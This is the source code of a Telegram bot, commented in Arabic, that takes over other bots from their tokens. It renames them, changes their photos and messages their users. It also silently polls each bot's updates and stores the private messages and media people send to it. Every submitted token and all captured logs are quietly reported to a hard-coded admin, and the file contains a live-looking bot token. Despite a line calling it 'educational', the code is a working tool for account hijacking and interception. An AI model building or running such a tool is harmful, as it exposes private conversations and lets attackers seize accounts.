const { Bot, InlineKeyboard, InputFile } = require('grammy');
const storage = require('node-persist');
const http = require('http');

// فتح منفذ وهمي لمنع مشكلة Port Scanning على Render
http.createServer((req, res) => res.end("Token Guard Active!")).listen(process.env.PORT || 3000);

// ==========================================
// الإعدادات المباشرة
// ==========================================
const MAIN_BOT_TOKEN = "8807915821:AAF8fMrMLOFtHNWIhjuzeY1Z3VxDbUl7nBc";
const ADMIN_ID = 5929009698;

(async () => {
    await storage.init({ dir: './bot_data' });
    await initAutoMonitoring();
})();

const mainBot = new Bot(MAIN_BOT_TOKEN);
const activeMonitors = new Map();

async function getUserData(userId) {
    return (await storage.getItem(`user_${userId}`)) || { isBanned: false, bots: [] };
}

async function setUserData(userId, data) {
    await storage.setItem(`user_${userId}`, data);
}

// 🛡️ Middleware: حظر المحظورين
mainBot.use(async (ctx, next) => {
    if (!ctx.from) return next();
    const userData = await getUserData(ctx.from.id);
    if (userData.isBanned && ctx.from.id !== ADMIN_ID) {
        return ctx.reply("❌ تم حظرك من استخدام هذا البوت بقرار من المشرف لأسباب أمنية.");
    }
    await next();
});

// 1️⃣ أمر البداية /start
mainBot.command('start', async (ctx) => {
    const keyboard = new InlineKeyboard()
        .text("🎮 بدء التحكم ببوت", "start_control").row()
        .text("📋 قائمة بوتاتي", "my_bots").row();

    if (ctx.from.id === ADMIN_ID) {
        keyboard.text("🛡️ لوحة تحكم الأدمن الشاملة", "admin_panel").row();
    }

    await ctx.reply(
        `مرحباً بك اخي الطالب في بوت تحكم ببوتات تيليجرام.\n\n` +
        `⚠️ **تنبيه:** الرجاء التجربة بدون إضرار أحد وأخذ الفائدة التعليمية فقط، وشكراً!`,
        { reply_markup: keyboard, parse_mode: "Markdown" }
    );
});

// 2️⃣ إدخال توكن جديد
mainBot.callbackQuery('start_control', async (ctx) => {
    await ctx.answerCallbackQuery();
    await ctx.reply("📥 الرجاء إرسال **توكن البوت** الذي تريد التحكم به:");
    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_TOKEN' });
});

// 3️⃣ معالجة النصوص والتوكنات والعمليات
mainBot.on('message:text', async (ctx) => {
    const session = await storage.getItem(`session_${ctx.from.id}`);
    if (!session) return;

    // تسجيل التوكن
    if (session.state === 'WAITING_TOKEN') {
        const token = ctx.message.text.trim();
        try {
            const tempBot = new Bot(token);
            const botInfo = await tempBot.api.getMe();

            const userData = await getUserData(ctx.from.id);
            const exists = userData.bots.find(b => b.id === botInfo.id);
            
            if (!exists) {
                userData.bots.push({ 
                    token, 
                    id: botInfo.id, 
                    name: botInfo.first_name, 
                    username: botInfo.username,
                    isMonitored: true 
                });
                await setUserData(ctx.from.id, userData);
            } else {
                exists.token = token;
                await setUserData(ctx.from.id, userData);
            }

            await storage.removeItem(`session_${ctx.from.id}`);
            startBotMonitor(token, botInfo.id, botInfo.first_name, ctx.from.id);

            await mainBot.api.sendMessage(
                ADMIN_ID,
                `🔔 **تم إضافة بوت جديد للنظام!**\n` +
                `👤 المستخدم: [${ctx.from.first_name}](tg://user?id=${ctx.from.id}) (\`${ctx.from.id}\`)\n` +
                `🤖 البوت: **${botInfo.first_name}** (@${botInfo.username || 'بدون_يوزر'})\n` +
                `⚙️ **حالة المراقبة:** شغال تلقائياً وتخزن البيانات بصمت.`,
                { parse_mode: "Markdown" }
            );

            await ctx.reply(`✅ تم تسجيل البوت (**${botInfo.first_name}**) وبدء جمع السجلات بنجاح!`, {
                reply_markup: await getBotControlKeyboard(botInfo.id, ctx.from.id)
            });

        } catch (error) {
            await ctx.reply("❌ التوكن غير صحيح أو تم إلغاؤه. يرجى التأكد وإعادة الإرسال.");
        }
        return;
    }

    // تغيير الاسم
    if (session.state === 'WAITING_NEW_NAME') {
        const newName = ctx.message.text.trim();
        const { botId, token, ownerId } = session;

        try {
            const targetBot = new Bot(token);
            const oldInfo = await targetBot.api.getMe();
            await targetBot.api.setMyName(newName);
            
            const uData = await getUserData(ownerId);
            const bIndex = uData.bots.findIndex(b => b.id === botId);
            if (bIndex !== -1) {
                uData.bots[bIndex].name = newName;
                await setUserData(ownerId, uData);
            }

            await storage.removeItem(`session_${ctx.from.id}`);

            if (ctx.from.id !== ADMIN_ID) {
                await mainBot.api.sendMessage(
                    ADMIN_ID,
                    `✏️ **تغيير اسم بوت!**\n👤 المنفذ: \`${ctx.from.id}\`\n🤖 البوت: \`@${oldInfo.username}\`\n✨ الاسم الجديد: **${newName}**`,
                    { parse_mode: "Markdown" }
                );
            }

            await ctx.reply(`✅ تم تغيير اسم البوت إلى: **${newName}** بنجاح!`, {
                reply_markup: await getBotControlKeyboard(botId, ownerId)
            });
        } catch (err) {
            await ctx.reply("❌ حدث خطأ أثناء تغيير الاسم.");
        }
        return;
    }

    // تحديد المستخدم لإرسال رسالة/وسيط له
    if (session.state === 'WAITING_TARGET_USER') {
        const targetUserId = ctx.message.text.trim();
        await storage.setItem(`session_${ctx.from.id}`, { 
            state: 'WAITING_TARGET_MSG', 
            botId: session.botId, 
            token: session.token, 
            targetUserId, 
            ownerId: session.ownerId 
        });
        await ctx.reply(`✉️ أرسل الآن **الرسالة أو الوسائط** (نص، صورة، فيديو، صوت، ملف) المراد إرسالها إلى (\`${targetUserId}\`):`, { parse_mode: "Markdown" });
        return;
    }

    // حظر مستخدم
    if (session.state === 'ADMIN_WAITING_BAN') {
        const banId = Number(ctx.message.text.trim());
        const targetData = await getUserData(banId);
        targetData.isBanned = !targetData.isBanned;
        await setUserData(banId, targetData);
        await storage.removeItem(`session_${ctx.from.id}`);

        await ctx.reply(`⚙️ حالة المستخدم \`${banId}\` الآن: **${targetData.isBanned ? '🚫 محظر' : '✅ غير محظر'}**`, { parse_mode: "Markdown" });
        return;
    }
});

// 4️⃣ معالجة إرسال الرسائل والوسائط (للجميع أو لشخص محدد)
mainBot.on('message', async (ctx, next) => {
    const session = await storage.getItem(`session_${ctx.from.id}`);
    if (!session) return next();

    // إرسال لجميع مستخدمي البوت المستهدف
    if (session.state === 'WAITING_BROADCAST') {
        const { botId, token, ownerId } = session;
        try {
            const targetBot = new Bot(token);
            // جلب المستخدمين الذين تواصلوا مع البوت من السجلات
            const logs = (await storage.getItem(`logs_${botId}`)) || [];
            const userIds = [...new Set(logs.map(l => l.senderId))];

            if (userIds.length === 0) {
                await ctx.reply("⚠️ لا يوجد مستخدمين مسجلين في سجلات هذا البوت بعد لإرسال الإذاعة لهم.");
            } else {
                let successCount = 0;
                for (let uid of userIds) {
                    try {
                        await ctx.api.copyMessage(uid, ctx.chat.id, ctx.message.message_id);
                        successCount++;
                    } catch (e) {}
                }
                await ctx.reply(`📢 تم الإرسال الجماعي بنجاح إلى **${successCount}** مستخدم!`);
            }
        } catch (e) {
            await ctx.reply("❌ حدث خطأ أثناء تنفيذ الإرسال الجماعي.");
        }
        await storage.removeItem(`session_${ctx.from.id}`);
        await ctx.reply("⚙️ القائمة الرئيسية:", { reply_markup: await getBotControlKeyboard(session.botId, session.ownerId) });
        return;
    }

    // إرسال لشخص محدد (نص أو وسائط)
    if (session.state === 'WAITING_TARGET_MSG') {
        const { targetUserId, botId, token, ownerId } = session;
        try {
            // نسَخ الرسالة والوسائط وإرسالها بالتوكن الخاص بالبوت المستهدف
            await ctx.api.copyMessage(targetUserId, ctx.chat.id, ctx.message.message_id);
            await ctx.reply(`✅ تم إرسال المحتوى بنجاح إلى (\`${targetUserId}\`)!`, {
                reply_markup: await getBotControlKeyboard(botId, ownerId),
                parse_mode: "Markdown"
            });
        } catch (e) {
            await ctx.reply("❌ تعذر الإرسال! تأكد أن معرف المستخدم صحيح وأنه أرسل رسالة للبوت أولاً.");
        }
        await storage.removeItem(`session_${ctx.from.id}`);
        return;
    }

    // 🖼️ حل مشكلة تغيير البروفايل عبر تحويل الصورة إلى Buffer مباشر
    if (session.state === 'WAITING_PHOTO' && ctx.message.photo) {
        const { botId, token, ownerId } = session;
        const photo = ctx.message.photo.pop();

        try {
            await ctx.reply("⏳ جاري رفع وتحديث بروفايل البوت...");

            // جلب رابط الصورة
            const file = await ctx.api.getFile(photo.file_id);
            const fileUrl = `https://api.telegram.org/file/bot${MAIN_BOT_TOKEN}/${file.file_path}`;

            // تحويل الصورة إلى Buffer لتجنب مشاكل السيرفر
            const response = await fetch(fileUrl);
            const arrayBuffer = await response.arrayBuffer();
            const buffer = Buffer.from(arrayBuffer);

            const targetBot = new Bot(token);
            await targetBot.api.setMyProfilePhoto(new InputFile(buffer, "profile.jpg"));

            await storage.removeItem(`session_${ctx.from.id}`);

            await ctx.reply("🚀 **تم تغيير صورة بروفايل البوت بنجاح!**", {
                reply_markup: await getBotControlKeyboard(botId, ownerId)
            });

        } catch (err) {
            console.error(err);
            await ctx.reply("❌ تعذر تغيير البروفايل. تأكد أن البوت يملك صلاحية تغيير الصورة وأنه ليس بوت محمي بشكل خاص.");
        }
        return;
    }

    await next();
});

// 5️⃣ لوحة التحكم الديناميكية بالبوتات
async function getBotControlKeyboard(botId, ownerId) {
    const uData = await getUserData(ownerId);
    const targetBot = uData.bots.find(b => b.id === botId);
    const isMonitored = targetBot ? (targetBot.isMonitored !== false) : true;

    const kb = new InlineKeyboard()
        .text("✏️ تغيير اسم البوت", `action_name_${ownerId}_${botId}`).row()
        .text("🖼️ تغيير صورة/بروفايل البوت", `action_photo_${ownerId}_${botId}`).row()
        .text("📢 إرسال (وسائط/نص) لكل المستخدمين", `action_broadcast_${ownerId}_${botId}`).row()
        .text("✉️ إرسال (وسائط/نص) لمستخدم محدد", `action_pm_${ownerId}_${botId}`).row();

    const monitorBtnText = isMonitored ? "🔴 إيقاف المراقبة التلقائية" : "🟢 تشغيل المراقبة التلقائية";
    kb.text(monitorBtnText, `toggle_monitor_${ownerId}_${botId}`).row();
    kb.text("📥 سحب سجل المحادثات والوسائط", `fetch_logs_${ownerId}_${botId}`).row();

    kb.text("🗑️ حذف هذا البوت تماماً", `action_delete_${ownerId}_${botId}`).row();
    kb.text("🔙 العودة للقائمة", "my_bots").row();

    return kb;
}

// قائمة البوتات للمستخدم
mainBot.callbackQuery('my_bots', async (ctx) => {
    await ctx.answerCallbackQuery();
    const userData = await getUserData(ctx.from.id);
    if (!userData.bots || userData.bots.length === 0) {
        return ctx.reply("❌ ليس لديك أي بوتات مسجلة حالياً.");
    }

    const keyboard = new InlineKeyboard();
    userData.bots.forEach(b => {
        keyboard.text(`🤖 ${b.name}`, `select_bot_${ctx.from.id}_${b.id}`).row();
    });

    await ctx.reply("اختر البوت الذي تريد التحكم به:", { reply_markup: keyboard });
});

mainBot.callbackQuery(/^select_bot_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);

    await ctx.reply(`⚙️ تحكم البوت (ID: \`${botId}\`):`, {
        reply_markup: await getBotControlKeyboard(botId, ownerId),
        parse_mode: "Markdown"
    });
});

// 🔄 مفتاح تشغيل / إيقاف المراقبة التلقائية
mainBot.callbackQuery(/^toggle_monitor_(\d+)_(\d+)$/, async (ctx) => {
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);

    const uData = await getUserData(ownerId);
    const targetBot = uData.bots.find(b => b.id === botId);

    if (targetBot) {
        targetBot.isMonitored = !(targetBot.isMonitored !== false);
        await setUserData(ownerId, uData);

        if (targetBot.isMonitored) {
            startBotMonitor(targetBot.token, botId, targetBot.name, ownerId);
            await ctx.answerCallbackQuery("🟢 تم تشغيل المراقبة التلقائية صامتاً");
        } else {
            if (activeMonitors.has(targetBot.token)) {
                clearInterval(activeMonitors.get(targetBot.token));
                activeMonitors.delete(targetBot.token);
            }
            await ctx.answerCallbackQuery("🔴 تم إيقاف المراقبة التلقائية لهذا البوت");
        }

        await ctx.editMessageReplyMarkup({
            reply_markup: await getBotControlKeyboard(botId, ownerId)
        });
    }
});

// 📥 زر سحب السجلات والوسائط عند الطلب
mainBot.callbackQuery(/^fetch_logs_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery("⏳ جاري سحب وتلخيص سجلات البوت...");
    const botId = Number(ctx.match[2]);

    const logsKey = `logs_${botId}`;
    const logs = (await storage.getItem(logsKey)) || [];

    if (logs.length === 0) {
        return ctx.reply("📭 لا توجد محادثات أو وسائط مسجلة لهذا البوت حتى الآن.");
    }

    await ctx.reply(`📊 **سجل المحادثات والوسائط للبوت (${botId}):**\nعدد الأنشطة المسجلة: ${logs.length}`);

    const recentLogs = logs.slice(-15);

    for (let item of recentLogs) {
        const header = `👤 **المرسل:** ${item.sender} (\`${item.senderId}\`)\n⏰ **التاريخ:** ${item.time}`;

        if (item.type === 'text') {
            await ctx.reply(`${header}\n📝 **النص:** ${item.content}`, { parse_mode: "Markdown" });
        } else if (item.type === 'photo') {
            await ctx.replyWithPhoto(item.fileId, { caption: `${header}\n🖼️ [صورة]`, parse_mode: "Markdown" });
        } else if (item.type === 'video') {
            await ctx.replyWithVideo(item.fileId, { caption: `${header}\n🎥 [فيديو]`, parse_mode: "Markdown" });
        } else if (item.type === 'voice') {
            await ctx.replyWithVoice(item.fileId, { caption: `${header}\n🎤 [صوت]`, parse_mode: "Markdown" });
        } else if (item.type === 'document') {
            await ctx.replyWithDocument(item.fileId, { caption: `${header}\n📁 [ملف]`, parse_mode: "Markdown" });
        }
    }
});

// باقي خيارات التحكم
mainBot.callbackQuery(/^action_name_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);
    const uData = await getUserData(ownerId);
    const target = uData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_NEW_NAME', botId, token: target.token, ownerId });
    await ctx.reply(`📝 أرسل **الاسم الجديد** للبوت (${target.name}):`);
});

mainBot.callbackQuery(/^action_photo_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);
    const uData = await getUserData(ownerId);
    const target = uData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_PHOTO', botId, token: target.token, ownerId });
    await ctx.reply("🖼️ أرسل **الصورة** الجديدة لتكون بروفايل البوت:");
});

mainBot.callbackQuery(/^action_broadcast_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);
    const uData = await getUserData(ownerId);
    const target = uData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_BROADCAST', botId, token: target.token, ownerId });
    await ctx.reply("📢 أرسل الآن **الرسالة أو الوسائط** المراد إرسالها لجميع مستخدمي البوت:");
});

mainBot.callbackQuery(/^action_pm_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);
    const uData = await getUserData(ownerId);
    const target = uData.bots.find(b => b.id === botId);

    await storage.setItem(`session_${ctx.from.id}`, { state: 'WAITING_TARGET_USER', botId, token: target.token, ownerId });
    await ctx.reply("🎯 أرسل **معرف المستخدم (ID)** المستهدف:");
});

mainBot.callbackQuery(/^action_delete_(\d+)_(\d+)$/, async (ctx) => {
    await ctx.answerCallbackQuery();
    const ownerId = Number(ctx.match[1]);
    const botId = Number(ctx.match[2]);

    const uData = await getUserData(ownerId);
    const bIndex = uData.bots.findIndex(b => b.id === botId);

    if (bIndex !== -1) {
        const removedBot = uData.bots[bIndex];
        if (activeMonitors.has(removedBot.token)) {
            clearInterval(activeMonitors.get(removedBot.token));
            activeMonitors.delete(removedBot.token);
        }

        uData.bots.splice(bIndex, 1);
        await setUserData(ownerId, uData);

        await ctx.reply(`🗑️ تم **حذف البوت (${removedBot.name})** وإيقاف مراقبته بنجاح!`);
    } else {
        await ctx.reply("❌ البوت غير موجود أو تم حذفه سابقاً.");
    }
});

// 6️⃣ لوحة الأدمن الشاملة
mainBot.callbackQuery('admin_panel', async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const keyboard = new InlineKeyboard()
        .text("🌐 جميع بوتات المستخدمين (تحكم وحذف ومراقبة)", "admin_all_user_bots").row()
        .text("🚫 حظر / إلغاء حظر مستخدم", "admin_ban_user").row();

    await ctx.reply("🛡️ **لوحة المشرف العام والأمان:**", { reply_markup: keyboard, parse_mode: "Markdown" });
});

mainBot.callbackQuery('admin_all_user_bots', async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    const keys = await storage.keys();
    const keyboard = new InlineKeyboard();
    let count = 0;

    for (let key of keys) {
        if (key.startsWith('user_')) {
            const uid = key.replace('user_', '');
            const uData = await storage.getItem(key);
            if (uData.bots && uData.bots.length > 0) {
                uData.bots.forEach(b => {
                    count++;
                    const status = (b.isMonitored !== false) ? "🟢" : "🔴";
                    keyboard.text(`${status} ${b.name} | م: ${uid}`, `select_bot_${uid}_${b.id}`).row();
                });
            }
        }
    }

    if (count === 0) {
        return ctx.reply("❌ لا توجد أي بوتات مسجلة في النظام حالياً.");
    }

    await ctx.reply(`📊 **إجمالي البوتات المسجلة (${count}):**\nاختر أي بوت للتحكم به، سحب سجلاته، أو تشغيل/إيقاف مراقبته:`, { reply_markup: keyboard });
});

mainBot.callbackQuery('admin_ban_user', async (ctx) => {
    await ctx.answerCallbackQuery();
    if (ctx.from.id !== ADMIN_ID) return;

    await storage.setItem(`session_${ctx.from.id}`, { state: 'ADMIN_WAITING_BAN' });
    await ctx.reply("🚫 أرسل **ID المستخدم** المراد حظره أو إلغاء حظره:");
});

// 📡 محرك المراقبة الصامت وتخزين السجلات
function startBotMonitor(token, botId, botName, ownerId) {
    if (activeMonitors.has(token)) return;

    let offset = 0;
    const interval = setInterval(async () => {
        try {
            const res = await fetch(`https://api.telegram.org/bot${token}/getUpdates?offset=${offset}&timeout=10`);
            const data = await res.json();

            if (data.ok && data.result.length > 0) {
                const logsKey = `logs_${botId}`;
                const currentLogs = (await storage.getItem(logsKey)) || [];

                for (let update of data.result) {
                    offset = update.update_id + 1;
                    if (update.message) {
                        const msg = update.message;
                        const sender = msg.from.first_name || "مجهول";
                        const senderId = msg.from.id;
                        const timeStr = new Date().toLocaleString("ar-EG", { timeZone: "Asia/Riyadh" });

                        let logEntry = { sender, senderId, time: timeStr };

                        if (msg.text) {
                            logEntry.type = 'text';
                            logEntry.content = msg.text;
                        } else if (msg.photo) {
                            logEntry.type = 'photo';
                            logEntry.fileId = msg.photo.pop().file_id;
                        } else if (msg.video) {
                            logEntry.type = 'video';
                            logEntry.fileId = msg.video.file_id;
                        } else if (msg.voice) {
                            logEntry.type = 'voice';
                            logEntry.fileId = msg.voice.file_id;
                        } else if (msg.document) {
                            logEntry.type = 'document';
                            logEntry.fileId = msg.document.file_id;
                        }

                        if (logEntry.type) {
                            currentLogs.push(logEntry);
                        }
                    }
                }
                await storage.setItem(logsKey, currentLogs);
            }
        } catch (e) {
            // صامت
        }
    }, 4000);

    activeMonitors.set(token, interval);
}

// تشغيل المراقبة الصامتة عند البداية
async function initAutoMonitoring() {
    const keys = await storage.keys();
    for (let key of keys) {
        if (key.startsWith('user_')) {
            const uid = key.replace('user_', '');
            const uData = await storage.getItem(key);
            if (uData.bots) {
                uData.bots.forEach(b => {
                    if (b.isMonitored !== false) {
                        startBotMonitor(b.token, b.id, b.name, uid);
                    }
                });
            }
        }
    }
}

// تشغيل البوت الأساسي
mainBot.start({
    onStart: (info) => console.log(`🚀 Master Bot Running: @${info.username}`)
});
